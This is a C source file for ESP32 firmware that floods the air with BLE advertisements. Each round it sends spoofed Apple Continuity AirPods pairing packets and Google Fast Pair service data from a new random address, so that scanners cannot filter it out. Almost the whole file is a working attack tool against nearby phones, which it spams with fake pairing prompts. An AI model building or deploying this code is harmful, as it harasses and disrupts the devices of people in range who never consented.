/*
 * ble_spam.c — raw BLE advertising flood (Apple Continuity + Fast Pair).
 *
 * Bluedroid only; BLE-only controller mode. Random resolvable-ish address per
 * round so the scanner cannot dedupe us.
 */
#include "esp_bt.h"
#include "esp_bt_main.h"
#include "esp_gap_ble_api.h"
#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "spyscan_out.h"
#include <string.h>

static const char *TAG = "ble";

/* 31 bytes. Continuity proximity-pair, AirPods Gen 2 model. */
static const uint8_t AIRPODS[] = {
    0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x02, 0x20, 0x75, 0xAA,
    0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12,
    0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12};
/* Fast Pair service data. 0x112233 is a placeholder model ID. */
static const uint8_t FASTPAIR[] = {0x03, 0x03, 0x2C, 0xFE, 0x06, 0x16, 0x2C,
                                   0xFE, 0x11, 0x22, 0x33, 0x02, 0x0A, 0x00};

static bool s_bt_up = false;

static esp_ble_adv_params_t ADV = {
    .adv_int_min = 0x20,
    .adv_int_max = 0x20,
    .adv_type = ADV_TYPE_IND,
    .own_addr_type = BLE_ADDR_TYPE_RANDOM,
    .channel_map = ADV_CHNL_ALL,
    .adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY,
};

static void gap_cb(esp_gap_ble_cb_event_t ev, esp_ble_gap_cb_param_t *p) {
  if (ev == ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT) {
    esp_ble_gap_start_advertising(&ADV);
  }
}

bool ble_up(void) {
  if (s_bt_up)
    return true;

  esp_bt_controller_config_t cfg = BT_CONTROLLER_INIT_CONFIG_DEFAULT();
  if (esp_bt_controller_init(&cfg) != ESP_OK)
    return false;
  if (esp_bt_controller_enable(ESP_BT_MODE_BLE) != ESP_OK)
    return false;
  if (esp_bluedroid_init() != ESP_OK)
    return false;
  if (esp_bluedroid_enable() != ESP_OK)
    return false;
  esp_ble_gap_register_callback(gap_cb);
  s_bt_up = true;
  ESP_LOGI(TAG, "BLE controller up");
  return true;
}

void ble_down(void) {
  if (!s_bt_up)
    return;
  esp_ble_gap_stop_advertising();
  esp_bluedroid_disable();
  esp_bluedroid_deinit();
  esp_bt_controller_disable();
  esp_bt_controller_deinit();
  s_bt_up = false;
}

static void adv_once(const uint8_t *data, size_t len) {
  esp_ble_gap_config_adv_data_raw((uint8_t *)data, (uint32_t)len);
  vTaskDelay(pdMS_TO_TICKS(60));
  esp_ble_gap_stop_advertising();
}

void ble_flood(uint16_t rounds) {
  if (!ble_up()) {
    sc_out("X,%lu,ble,0,no_controller\n",
           (unsigned long)(esp_timer_get_time() / 1000));
    return;
  }
  for (uint16_t r = 0; r < rounds; r++) {
    esp_bd_addr_t a;
    for (int i = 0; i < 6; i++)
      a[i] = esp_random() & 0xFF;
    a[0] |= 0xC0; /* static random address */
    esp_ble_gap_set_rand_addr(a);

    adv_once(AIRPODS, sizeof AIRPODS);
    adv_once(FASTPAIR, sizeof FASTPAIR);

    if (r % 4 == 0)
      sc_out("X,%lu,ble,%u,run\n", (unsigned long)(esp_timer_get_time() / 1000),
             r);
    vTaskDelay(pdMS_TO_TICKS(20));
  }
  sc_out("X,%lu,ble,%u,done\n", (unsigned long)(esp_timer_get_time() / 1000),
         rounds);
}